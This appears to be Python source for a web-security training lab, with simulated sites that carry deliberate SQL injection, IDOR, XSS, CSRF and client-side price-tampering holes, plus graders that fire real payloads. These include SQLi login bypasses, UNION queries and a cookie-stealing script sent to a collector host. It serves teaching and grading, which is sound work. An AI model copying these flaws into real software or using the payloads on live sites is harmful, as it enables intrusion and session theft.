"""Simulated websites. Pages are plain strings, and the bookshop runs on a throwaway in-memory database."""
from __future__ import annotations

import hashlib
import re
import sqlite3
from dataclasses import dataclass, field
from html import escape as e
from urllib.parse import parse_qsl, quote

from .hashes import md5

STATUS = {200: "200 OK", 302: "302 Found", 403: "403 Forbidden", 404: "404 Not Found", 405: "405 Method Not Allowed", 500: "500 Internal Server Error"}


@dataclass
class Resp:
    body: str = ""
    status: int = 200
    headers: list[tuple[str, str]] = field(default_factory=list)

    @property
    def status_line(self): return STATUS[self.status]

    def finish(self):
        self.headers = [("Server", "nginx"), ("Content-Type", "text/html; charset=utf-8"), ("Content-Length", str(len(self.body.encode())))] + self.headers
        return self


class Site:
    """Routes are methods named page_<name>; '/' is page_home."""

    def handle(self, method, path, query, body, cookies, headers) -> Resp:
        name = path.strip("/").replace("-", "_").replace("/", "_") or "home"
        fn = getattr(self, "page_" + name, None) if name.isidentifier() else None
        if not fn:
            return Resp(self.layout("Not found", "<p>There is no page at this address.</p>", cookies), 404).finish()
        q = dict(parse_qsl(query[:4000], keep_blank_values=True, max_num_fields=50)) if query else {}
        f = dict(parse_qsl(body[:4000], keep_blank_values=True, max_num_fields=50)) if body else {}
        return fn(method.upper(), q, f, cookies).finish()


# ---------------------------------------------------------------------------------------------------- bookshop

BOOKS = [
    (1, "Gitanjali", "Rabindranath Tagore", 220, "Poetry", 1), (2, "Meghaduta", "Kalidasa", 180, "Poetry", 1),
    (3, "Godan", "Munshi Premchand", 250, "Novel", 1), (4, "Pather Panchali", "Bibhutibhushan Bandyopadhyay", 310, "Novel", 1),
    (5, "Anandamath", "Bankim Chandra Chattopadhyay", 200, "Novel", 1), (6, "Arthashastra", "Kautilya", 450, "Classics", 1),
    (7, "Panchatantra", "Vishnu Sharma", 150, "Classics", 1), (8, "Leaves of Grass", "Walt Whitman", 290, "Poetry", 1),
    (9, "The Monsoon Ledger", "Not announced yet", 999, "Novel", 0),
]

SAFE_FUNCS = {"substr", "substring", "length", "count", "group_concat", "lower", "upper", "hex", "unicode", "char", "instr", "like", "glob",
              "coalesce", "ifnull", "nullif", "iif", "abs", "min", "max", "sum", "avg", "round", "typeof", "sqlite_version", "trim", "ltrim",
              "rtrim", "replace", "quote", "cast", "total", "string_agg", "concat", "concat_ws"}


def lab_db(script: str, rows: dict[str, list]) -> sqlite3.Connection:
    """An in-memory database where only SELECT works and runaway queries are stopped."""
    db = sqlite3.connect(":memory:", check_same_thread=False, isolation_level=None)
    db.executescript(script)
    for table, items in rows.items():
        db.executemany(f"INSERT INTO {table} VALUES ({','.join('?' * len(items[0]))})", items)
    for limit, value in ((sqlite3.SQLITE_LIMIT_LENGTH, 50_000), (sqlite3.SQLITE_LIMIT_SQL_LENGTH, 6_000), (sqlite3.SQLITE_LIMIT_EXPR_DEPTH, 60),
                         (sqlite3.SQLITE_LIMIT_COMPOUND_SELECT, 12), (sqlite3.SQLITE_LIMIT_LIKE_PATTERN_LENGTH, 60), (sqlite3.SQLITE_LIMIT_ATTACHED, 0),
                         (sqlite3.SQLITE_LIMIT_COLUMN, 100)):
        db.setlimit(limit, value)

    def guard(action, a1, a2, dbname, src):
        if action in (sqlite3.SQLITE_SELECT, sqlite3.SQLITE_READ):
            return sqlite3.SQLITE_OK
        if action == sqlite3.SQLITE_FUNCTION and (a2 or "").lower() in SAFE_FUNCS:
            return sqlite3.SQLITE_OK
        return sqlite3.SQLITE_DENY
    db.set_authorizer(guard)
    return db


def query(db, sql, params=()):
    ticks = 0

    def stop():
        nonlocal ticks
        ticks += 1
        return ticks > 200  # about 200k steps
    db.set_progress_handler(stop, 1000)
    return db.execute(sql, params).fetchmany(100)


class Bookshop(Site):
    def __init__(self, secrets):
        self.s, self.patch = secrets, "none"
        users = [(1, "ravi", md5("sunshine1"), "customer"), (2, "admin", md5("Xk!" + secrets.flag("pw")), "admin"),
                 (3, "librarian", md5(self.staff_password(secrets)), "staff")]
        self.db = lab_db("""CREATE TABLE books(id INTEGER, title TEXT, author TEXT, price INTEGER, category TEXT, released INTEGER);
                            CREATE TABLE users(id INTEGER, username TEXT, password TEXT, role TEXT);
                            CREATE TABLE back_office(id INTEGER, note TEXT);""",
                         {"books": BOOKS, "users": users, "back_office": [(1, "Order more shelves"), (2, secrets.flag("union_jack"))]})
        self.stock = lab_db("CREATE TABLE stock(book_id INTEGER, qty INTEGER); CREATE TABLE settings(name TEXT, value TEXT);",
                            {"stock": [(b[0], 0 if b[0] in (5, 8) else 3 + b[0]) for b in BOOKS if b[5]],
                             "settings": [("safe_pin", self.pin(secrets)), ("opening_hours", "10 to 18")]})

    @staticmethod
    def staff_password(s): return s.pick("lib", ["moonlight7", "bookworm", "paperback", "inkpot", "starlight", "teapot"])

    @staticmethod
    def pin(s): return str(s.num("pin", 1000, 9999))

    # -- the vulnerable (or patched) queries ----------------------------------------------------------
    def clean(self, v):
        if self.patch == "blacklist":
            for w in ("OR", "UNION", "--"):
                v = v.replace(w, "")
        return v

    def ask(self, db, sql, names, values):
        """Build the query the unsafe way, or pass values separately once patched."""
        if self.patch == "param":
            safe = sql.replace("'%{}%'", "'%' || {} || '%'").replace("'{}'", "{}").format(*["?"] * len(names))
            shown = safe + "\n-- values sent separately: " + ", ".join(repr(v) for v in values)
            return shown, query(db, safe, values)
        full = sql.format(*[self.clean(v) for v in values])
        return full, query(db, full)

    def err(self, ex, cookies, sql):
        if self.patch == "hide":
            return Resp(self.layout("Error", "<p>Something went wrong. Please try again.</p>", cookies), 500)
        return Resp(self.layout("Database error", f"<p class=err>SQLite error: {e(str(ex))}</p>{self.ran(sql)}", cookies), 500)

    def ran(self, sql):
        return "" if self.patch == "hide" else f"<details open><summary>What the server ran</summary><pre>{e(sql)}</pre></details>"

    # -- pages ------------------------------------------------------------------------------------------
    def token(self, uid): return hashlib.sha256(f"{uid}{self.s.flag('sess')}".encode()).hexdigest()[:24]

    def user(self, cookies):
        t = cookies.get("shop_session", "")
        for uid, name, role in query(self.db, "SELECT id, username, role FROM users"):
            if t == self.token(uid):
                return name, role
        return None

    def layout(self, title, body, cookies):
        u = self.user(cookies)
        who = f"<a href='/account'>{e(u[0])}</a> <a href='/logout'>Log out</a>" if u else "<a href='/login'>Log in</a>"
        return f"""<!doctype html><html><head><meta charset=utf-8><title>{e(title)} | Paperback Lane</title><style>
body{{margin:0;font:16px/1.5 Georgia,serif;color:#2b2320;background:#fbfaf7}}header{{background:#5b2333;color:#fff;padding:12px 20px;display:flex;gap:18px;flex-wrap:wrap;align-items:baseline}}
header b{{font-size:21px;margin-right:auto}}header a{{color:#fff}}main{{padding:20px;max-width:760px}}table{{border-collapse:collapse;width:100%}}td,th{{text-align:left;padding:7px 10px;border-bottom:1px solid #ddd3c8;overflow-wrap:anywhere}}
input{{font:inherit;padding:8px;border:1px solid #a89a8c;width:100%;max-width:330px;box-sizing:border-box}}button{{font:inherit;padding:8px 18px;background:#5b2333;color:#fff;border:0;margin-top:8px}}
pre{{background:#efe9df;padding:10px;white-space:pre-wrap;overflow-wrap:anywhere}}.err{{color:#a11}}summary{{margin-top:18px;color:#6b5d52}}label{{display:block;margin-top:10px}}</style></head>
<body><header><b>Paperback Lane</b><a href='/'>Books</a><a href='/stock'>Stock check</a>{who}</header><main><h2>{e(title)}</h2>{body}</main></body></html>"""

    def page_home(self, m, q, f, c):
        term = q.get("q", "")
        form = f"<form action='/' method=get><label>Search by title<br><input name=q value=\"{e(term)}\" autocomplete=off></label><button>Search</button></form>"
        sql = "SELECT id, title, author, price FROM books WHERE released = 1 AND title LIKE '%{}%'"
        try:
            ran, rows = self.ask(self.db, sql, ["q"], [term])
        except (sqlite3.Error, sqlite3.Warning) as ex:
            return self.err(ex, c, sql.format(self.clean(term)))
        body = "".join("<tr>" + "".join(f"<td>{e(str(v))}</td>" for v in r) + "</tr>" for r in rows)
        table = f"<table><tr><th>No.<th>Title<th>Author<th>Price (Rs)</tr>{body}</table>" if rows else "<p>No books match that search.</p>"
        return Resp(self.layout("Books", form + "<br>" + table + self.ran(ran), c))

    def page_login(self, m, q, f, c):
        form = ("<form action='/login' method=post><label>Username<br><input name=username autocomplete=off></label>"
                "<label>Password<br><input name=password type=password></label><button>Log in</button></form>")
        if m != "POST":
            return Resp(self.layout("Log in", form, c))
        u, p = f.get("username", ""), md5(f.get("password", ""))
        sql = "SELECT id, username, role FROM users WHERE username = '{}' AND password = '{}'"
        try:
            ran, rows = self.ask(self.db, sql, ["u", "p"], [u, p])
        except (sqlite3.Error, sqlite3.Warning) as ex:
            return self.err(ex, c, sql.format(self.clean(u), p))
        if not rows:
            return Resp(self.layout("Log in", "<p class=err>Wrong username or password.</p>" + form + self.ran(ran), c))
        ok = [r for r in rows if isinstance(r[0], int)]
        if not ok:
            return Resp(self.layout("Log in", "<p class=err>That account does not exist.</p>" + form + self.ran(ran), c))
        return Resp("", 302, [("Location", "/account"), ("Set-Cookie", f"shop_session={self.token(ok[0][0])}; HttpOnly")])

    def page_logout(self, m, q, f, c):
        return Resp("", 302, [("Location", "/"), ("Set-Cookie", "shop_session=; Max-Age=0")])

    def page_account(self, m, q, f, c):
        u = self.user(c)
        if not u:
            return Resp("", 302, [("Location", "/login")])
        extra = {"admin": f"<p>Shop safe code: <b>{self.s.flag('front_door')}</b></p>", "staff": "<p>Today: shelve the new poetry arrivals.</p>",
                 "customer": "<p>You have 2 past orders.</p>"}[u[1]]
        return Resp(self.layout("Your account", f"<p>Logged in as <b>{e(u[0])}</b>. Account type: <b>{e(u[1])}</b>.</p>{extra}", c))

    def page_stock(self, m, q, f, c):
        form = f"<form action='/stock' method=get><label>Book number<br><input name=id value=\"{e(q.get('id', '1'))}\" autocomplete=off></label><button>Check stock</button></form>"
        if "id" not in q:
            return Resp(self.layout("Stock check", form, c))
        try:
            _, rows = self.ask(self.stock, "SELECT qty FROM stock WHERE qty > 0 AND book_id = {}", ["id"], [q["id"]])
        except (sqlite3.Error, sqlite3.Warning):
            rows = []
        return Resp(self.layout("Stock check", form + f"<p><b>{'In stock' if rows else 'Not in stock'}</b></p>", c))

    # -- grading the student's fix ------------------------------------------------------------------------
    def attack_report(self):
        """Fire real attacks at the site as it is now. Returns [(name, got in?)]."""
        def get(path, **q): return self.handle("GET", path, "&".join(f"{k}={quote(v)}" for k, v in q.items()), "", {}, {}).body
        def login(u): return self.handle("POST", "/login", "", f"username={quote(u)}&password=x", {}, {}).status == 302
        return [("Log in as admin without the password", login("admin'--") or login("admin'/*") or login("admin' oR '1'='1")),
                ("See the unreleased book", any("Monsoon Ledger" in get("/", q=p) for p in ("' OR 1=1--", "' oR 1=1 oR title LIKE '"))),
                ("Read the back_office table", any("union_jack" in get("/", q=p) for p in (
                    "' UNION SELECT id,note,1,1 FROM back_office--", "' uNiOn SELECT id,note,1,1 FROM back_office WHERE '1' LIKE '"))),
                ("Guess the safe PIN digit by digit", "<b>In stock" in get("/stock", id="1 AND (SELECT length(value) FROM settings WHERE name='safe_pin')=4")
                 and "<b>Not in stock" in get("/stock", id="1 AND (SELECT length(value) FROM settings WHERE name='safe_pin')=5"))]

    def works(self):
        a = self.handle("GET", "/", "q=gitanjali", "", {}, {}).body
        b = self.handle("POST", "/login", "", "username=ravi&password=sunshine1", {}, {}).status
        return "Rabindranath" in a and b == 302


# ---------------------------------------------------------------------------------------------------- staff portal

class StaffDesk(Site):
    def __init__(self, secrets):
        self.s = secrets
        pay = lambda n, lo, hi: secrets.num(n, lo // 10, hi // 10) * 10
        self.slips = {2001: ("director", "Nandini Rao", "Director", 310000, secrets.flag("someone_elses_payslip")),
                      2040: ("alice", "Alice", "Project lead", pay("alice", 81000, 98000), ""),
                      2041: ("bob", "Bob", "Developer", pay("bob", 52000, 61000), ""), 2042: ("carol", "Carol", "Auditor", pay("carol", 62000, 79000), "")}

    def layout(self, title, body, cookies=None):
        return f"""<!doctype html><html><head><meta charset=utf-8><title>{e(title)} | StaffDesk</title><style>
body{{margin:0;font:16px/1.5 system-ui,sans-serif;color:#1c2b2a;background:#f3f7f6}}header{{background:#0d5c56;color:#fff;padding:12px 20px;display:flex;gap:18px;flex-wrap:wrap}}
header b{{margin-right:auto}}header a{{color:#fff}}main{{padding:20px;max-width:560px}}td,th{{text-align:left;padding:7px 18px 7px 0}}input{{font:inherit;padding:8px;width:100%;max-width:300px;box-sizing:border-box}}
button{{font:inherit;padding:8px 18px;background:#0d5c56;color:#fff;border:0;margin-top:10px}}label{{display:block;margin-top:10px}}.err{{color:#a11}}</style></head>
<body><header><b>StaffDesk</b>{"<span>Logged in as Bob</span><a href='/payslips'>My payslips</a><a href='/logout'>Log out</a>" if self.ok(cookies) else ''}</header><main><h2>{e(title)}</h2>{body}</main></body></html>"""

    def tok(self): return hashlib.sha256(self.s.flag("bob").encode()).hexdigest()[:20]
    def ok(self, c): return bool(c) and c.get("desk_session") == self.tok()

    def page_home(self, m, q, f, c):
        if self.ok(c):
            return Resp("", 302, [("Location", "/payslips")])
        form = ("<form action='/' method=post><label>Username<br><input name=username autocomplete=off></label>"
                "<label>Password<br><input name=password type=password></label><button>Log in</button></form>")
        if m == "POST":
            if f.get("username", "").lower() == "bob" and f.get("password") == "bob123":
                return Resp("", 302, [("Location", "/payslips"), ("Set-Cookie", f"desk_session={self.tok()}; HttpOnly")])
            form = "<p class=err>Wrong username or password. Use bob and bob123.</p>" + form
        return Resp(self.layout("Staff login", form, c))

    def page_logout(self, m, q, f, c): return Resp("", 302, [("Location", "/"), ("Set-Cookie", "desk_session=; Max-Age=0")])

    def page_payslips(self, m, q, f, c):
        if not self.ok(c):
            return Resp("", 302, [("Location", "/")])
        return Resp(self.layout("My payslips", "<p>You have one payslip.</p><p><a href='/payslip?id=2041'>Open payslip 2041</a></p>", c))

    def page_payslip(self, m, q, f, c):
        if not self.ok(c):
            return Resp("", 302, [("Location", "/")])
        # The bug this room teaches: it checks that someone is logged in, not that the payslip is theirs.
        s = self.slips.get(int(q["id"])) if q.get("id", "").isascii() and q.get("id", "").isdigit() and len(q["id"]) < 9 else None
        if not s:
            return Resp(self.layout("Payslip", "<p>No payslip has that number.</p>", c), 404)
        note = f"<p>Private note: <b>{s[4]}</b></p>" if s[4] else ""
        return Resp(self.layout(f"Payslip {q['id']}", f"<table><tr><th>Name<td>{s[1]}<tr><th>Job<td>{s[2]}<tr><th>Net pay<td>Rs {s[3]}</table>{note}", c))


# ---------------------------------------------------------------------------------------------------- XSS & CSRF

class Collector(Site):
    """The student's own request logger ('webhook'). A stolen cookie lands here."""

    def __init__(self):
        self.log: list[tuple[str, str]] = []

    def handle(self, method, path, query, body, cookies, headers) -> Resp:
        if (query or body) and path.rstrip("/") not in ("",):
            self.record(path, query or body)
        rows = "".join(f"<tr><td>{e(p)}</td><td>{e(q)}</td></tr>" for p, q in reversed(self.log[-40:]))
        page = ("<h2>Request logger</h2><p>This is your own machine. Anything a victim's browser is tricked into "
                "sending here is written down below. Refresh after you fire a payload.</p>"
                f"<table><tr><th>Path</th><th>Data received</th></tr>{rows or '<tr><td colspan=2>Nothing captured yet.</td></tr>'}</table>")
        return Resp(f"<!doctype html><html><head><meta charset=utf-8><title>Request logger</title><style>"
                    "body{font:16px system-ui,sans-serif;margin:0;padding:20px;color:#14110c}h2{margin-top:0}"
                    "table{border-collapse:collapse;width:100%}td,th{border:1px solid #ccc;padding:8px;text-align:left;word-break:break-all}"
                    f"</style></head><body>{page}</body></html>").finish()

    def record(self, path, data):
        self.log.append((path, data))
        self.log = self.log[-40:]


class ShelfTalk(Site):
    """A book-review site with stored XSS, reflected XSS and a CSRF-able account page."""

    def __init__(self, secrets, collector, collector_host):
        self.s = secrets
        self.collector = collector
        self.chost = collector_host
        self.patch: set[str] = set()                       # {"encode", "csrf"}
        self.mod_cookie = secrets.flag("borrowed_badge")   # the moderator session the student steals
        self.mod_email = "moderator@shelftalk.local"
        self.user_email = "reader@shelftalk.local"
        self.reviews = [("priya", "Loved every page, a quiet little classic."),
                        ("arjun", "Started slow but the last chapter earns it.")]

    # -- helpers -----------------------------------------------------------------------------------------
    def show(self, text):
        """How stored/reflected text is written into the page. Encoding is the fix."""
        return e(text) if "encode" in self.patch else text

    def token(self):
        return hashlib.sha256(f"reader{self.s.flag('borrowed_badge')}".encode()).hexdigest()[:20]

    def logged_in(self, c):
        return c.get("st_session") == self.token()

    def csrf_token(self):
        return hashlib.sha256(f"csrf{self.s.flag('borrowed_badge')}".encode()).hexdigest()[:16]

    def executes(self, text):
        """A rough model of a browser: would this stored text run script that reaches the student's logger?"""
        if "encode" in self.patch:
            return False
        low = text.lower()
        runs = "<script" in low or any(f"on{ev}=" in low for ev in ("error", "load", "mouseover", "click", "focus"))
        return runs and "document.cookie" in low and self.chost in text

    def moderator_views(self):
        """The moderator reads new reviews. Any working payload steals their cookie to the logger."""
        for _, text in self.reviews:
            if self.executes(text):
                self.collector.record("/steal", f"cookie=st_session={self.mod_cookie}")

    def layout(self, title, body, c):
        who = ("reader@shelftalk.local · <a href='/account'>Account</a> · <a href='/logout'>Log out</a>"
               if self.logged_in(c) else "<a href='/login'>Log in</a>")
        return f"""<!doctype html><html><head><meta charset=utf-8><title>{e(title)} | ShelfTalk</title><style>
body{{margin:0;font:16px/1.5 system-ui,sans-serif;color:#241c15;background:#faf7f2}}header{{background:#3a5a40;color:#fff;padding:12px 20px;display:flex;gap:16px;flex-wrap:wrap;align-items:baseline}}
header b{{font-size:20px;margin-right:auto}}header a{{color:#fff}}main{{padding:20px;max-width:720px}}textarea,input{{font:inherit;padding:8px;border:1px solid #9aa;border-radius:4px;width:100%;max-width:440px;box-sizing:border-box}}
button{{font:inherit;padding:8px 18px;background:#3a5a40;color:#fff;border:0;border-radius:4px;margin-top:8px;cursor:pointer}}.rev{{border-bottom:1px solid #e3ddd3;padding:10px 0}}.rev b{{color:#3a5a40}}
label{{display:block;margin-top:10px;font-weight:600}}.err{{color:#a11}}.ok{{color:#2a7}}</style></head>
<body><header><b>ShelfTalk</b><a href='/'>Reviews</a><a href='/search'>Search</a>{who}</header><main><h2>{e(title)}</h2>{body}</main></body></html>"""

    # -- pages -------------------------------------------------------------------------------------------
    def page_home(self, m, q, f, c):
        if m == "POST":
            author = (f.get("author") or "guest")[:40]
            self.reviews.append((author, f.get("review", "")[:2000]))
            self.moderator_views()
            return Resp("", 302, [("Location", "/")])
        items = "".join(f"<div class=rev><b>{self.show(a)}</b><div>{self.show(t)}</div></div>" for a, t in self.reviews[-12:])
        form = ("<h3>Leave a review</h3><form method=post action='/'>"
                "<label>Name</label><input name=author autocomplete=off>"
                "<label>Your review</label><textarea name=review rows=3></textarea><button>Post review</button></form>")
        return Resp(self.layout("Recent reviews", items + form, c))

    def page_search(self, m, q, f, c):
        term = q.get("q", "")
        form = f"<form method=get action='/search'><label>Search reviews</label><input name=q value=\"{e(term)}\" autocomplete=off><button>Search</button></form>"
        result = f"<p>No reviews matched <b>{self.show(term)}</b>.</p>" if term else ""
        return Resp(self.layout("Search", form + result, c))

    def page_login(self, m, q, f, c):
        form = ("<form method=post action='/login'><label>Username</label><input name=username autocomplete=off>"
                "<label>Password</label><input name=password type=password><button>Log in</button></form>"
                "<p>Use <b>reader</b> / <b>reader123</b>.</p>")
        if m == "POST":
            if f.get("username") == "reader" and f.get("password") == "reader123":
                return Resp("", 302, [("Location", "/account"), ("Set-Cookie", f"st_session={self.token()}; HttpOnly")])
            form = "<p class=err>Wrong username or password.</p>" + form
        return Resp(self.layout("Log in", form, c))

    def page_logout(self, m, q, f, c):
        return Resp("", 302, [("Location", "/"), ("Set-Cookie", "st_session=; Max-Age=0")])

    def page_account(self, m, q, f, c):
        if not self.logged_in(c):
            return Resp("", 302, [("Location", "/login")])
        hidden = f"<input type=hidden name=csrf_token value={self.csrf_token()}>" if "csrf" in self.patch else ""
        form = (f"<p>Your email address: <b>{e(self.user_email)}</b></p>"
                "<form method=post action='/account/email'><label>New email</label>"
                f"<input name=email autocomplete=off>{hidden}<button>Change email</button></form>")
        return Resp(self.layout("Your account", form, c))

    def page_account_email(self, m, q, f, c):
        if not self.logged_in(c):
            return Resp("", 302, [("Location", "/login")])
        if m != "POST":
            return Resp("", 302, [("Location", "/account")])
        if "csrf" in self.patch and f.get("csrf_token") != self.csrf_token():
            return Resp(self.layout("Blocked", "<p class=err>Missing or wrong CSRF token. Request rejected.</p>", c), 403)
        self.user_email = (f.get("email") or self.user_email)[:120]
        return Resp(self.layout("Email changed", f"<p class=ok>Your email is now <b>{e(self.user_email)}</b>.</p>", c))

    # -- the CSRF victim: the moderator's browser, logged in, auto-submitting the attacker's form ---------
    def mod_visits_csrf(self, html):
        """Simulate the logged-in moderator opening the attacker's page. Returns the new mod email, or None."""
        low = html.lower()
        if "account/email" not in low:
            return None
        if "method=post" not in low.replace('"', "").replace("'", "").replace(" ", ""):
            if "post" not in low:
                return None
        em = re.search(r"""name=['"]?email['"]?\s+value=['"]?([^'"> ]+)""", html, re.I) or \
             re.search(r"""value=['"]?([^'"> ]+)['"]?\s+name=['"]?email""", html, re.I)
        if not em:
            return None
        auto = ".submit()" in low or "onload" in low
        if not auto:
            return None
        if "csrf" in self.patch:              # the fix: the forged request has no valid token
            return None
        self.mod_email = em.group(1)[:120]
        return self.mod_email

    # -- firing the real attacks, to grade a fix (like Paperback Lane) -----------------------------------
    def reflected_ok(self):
        probe = "<script>alert(1)</script>"
        body = self.handle("GET", "/search", "q=" + quote(probe), "", {}, {}).body
        return probe in body

    def stored_ok(self):
        before = len(self.collector.log)
        self.reviews.append(("x", f"<script>new Image().src='http://{self.chost}/s?c='+document.cookie</script>"))
        self.moderator_views()
        self.reviews.pop()
        return len(self.collector.log) > before

    def works(self):
        return "ShelfTalk" in self.handle("GET", "/", "", "", {}, {}).body


# ---------------------------------------------------------------------------------------------------- request tampering (Burp-style)

class DepotCart(Site):
    """A shop that trusts the price and the role sent by the browser. Tamper the request to abuse it."""

    CATALOG = {"drone": 4999, "tripod": 1299, "battery": 899}

    def __init__(self, secrets):
        self.s = secrets
        self.patch: set[str] = set()   # {"server_price", "server_authz"}

    def layout(self, title, body, admin=False):
        tag = " · <b>admin</b>" if admin else ""
        return f"""<!doctype html><html><head><meta charset=utf-8><title>{e(title)} | DepotCart</title><style>
body{{margin:0;font:16px/1.5 system-ui,sans-serif;color:#1b1b1f;background:#f5f6f8}}header{{background:#13293d;color:#fff;padding:12px 20px;display:flex;gap:16px;flex-wrap:wrap}}
header b{{margin-right:auto}}header a{{color:#fff}}main{{padding:20px;max-width:680px}}.card{{background:#fff;border:1px solid #dde;border-radius:6px;padding:14px;margin:10px 0}}
button{{font:inherit;padding:8px 16px;background:#13293d;color:#fff;border:0;border-radius:4px;cursor:pointer}}input{{font:inherit;padding:6px;border:1px solid #9aa;border-radius:4px}}.ok{{color:#2a7;font-weight:600}}.big{{font-size:20px}}</style></head>
<body><header><b>DepotCart{tag}</b><a href='/'>Shop</a><a href='/account'>Account</a></header><main><h2>{e(title)}</h2>{body}</main></body></html>"""

    def page_home(self, m, q, f, c):
        cards = ""
        for name, price in self.CATALOG.items():
            cards += (f"<div class=card><b class=big>{name.title()}</b> — Rs {price}"
                      f"<form method=post action='/checkout'><input type=hidden name=item value={name}>"
                      f"<input type=hidden name=price value={price}>Quantity: <input name=qty value=1 size=3>"
                      "<button>Buy now</button></form></div>")
        return Resp(self.layout("Shop", "<p>The price travels inside the Buy request as a hidden field.</p>" + cards))

    def page_checkout(self, m, q, f, c):
        if m != "POST":
            return Resp("", 302, [("Location", "/")])
        item = f.get("item", "")
        if item not in self.CATALOG:
            return Resp(self.layout("Checkout", "<p>Unknown item.</p>"), 400)
        real = self.CATALOG[item]
        qty = max(1, min(99, intify(f.get("qty"), 1)))
        charged_each = real if "server_price" in self.patch else intify(f.get("price"), real)
        total = charged_each * qty
        proof = ""
        if charged_each < real and "server_price" not in self.patch:
            proof = f"<p class=ok>You paid less than the real price. Receipt code: {self.s.flag('short_changed')}</p>"
        return Resp(self.layout("Order confirmed",
                    f"<div class=card><p>{qty} x {item.title()}</p><p class=big>Total charged: <b>Rs {total}</b></p>"
                    f"<p>Real price: Rs {real * qty}</p>{proof}</div>"))

    def page_account(self, m, q, f, c):
        body = ("<p>Account type: <b>standard</b></p>"
                "<form method=post action='/account/update'><input type=hidden name=role value=standard>"
                "Display name: <input name=name value=Reader><button>Save profile</button></form>")
        return Resp(self.layout("Your account", body))

    def page_account_update(self, m, q, f, c):
        if m != "POST":
            return Resp("", 302, [("Location", "/account")])
        role = f.get("role", "standard").lower()
        if role in ("admin", "administrator") and "server_authz" not in self.patch:
            return Resp(self.layout("Profile saved", f"<p class=ok>You are now an administrator. Admin code: {self.s.flag('self_promoted')}</p>", admin=True))
        if role != "standard" and "server_authz" in self.patch:
            return Resp(self.layout("Profile saved", "<p>Saved. Your role is set by the server, so the role field was ignored.</p>"))
        return Resp(self.layout("Profile saved", "<p>Profile saved.</p>"))

    # firing the real attacks, to grade a fix
    def underpay_ok(self):
        r = self.handle("POST", "/checkout", "", "item=drone&price=1&qty=1", {}, {})
        return "short_changed" in r.body

    def promote_ok(self):
        r = self.handle("POST", "/account/update", "", "role=admin&name=x", {}, {})
        return "self_promoted" in r.body

    def works(self):
        return "DepotCart" in self.handle("GET", "/", "", "", {}, {}).body


def intify(v, default):
    try:
        return int(str(v).strip())
    except (ValueError, TypeError):
        return default
